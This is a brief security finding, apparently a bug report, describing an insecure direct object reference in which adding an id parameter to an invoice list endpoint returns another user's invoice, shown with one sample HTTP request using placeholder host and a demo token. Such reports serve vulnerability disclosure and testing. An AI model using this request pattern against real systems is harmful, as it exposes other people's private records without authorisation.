# IDOR via id query parameter

Adding an id parameter to the invoice list returns another user's invoice:

```
GET /t/{{TENANT}}/api/invoices?id=1042 HTTP/1.1
Host: {{DEMO_HOST}}
Authorization: Bearer ldg_demo_adaeze_7f3k9q
```

The response includes invoice 1042.
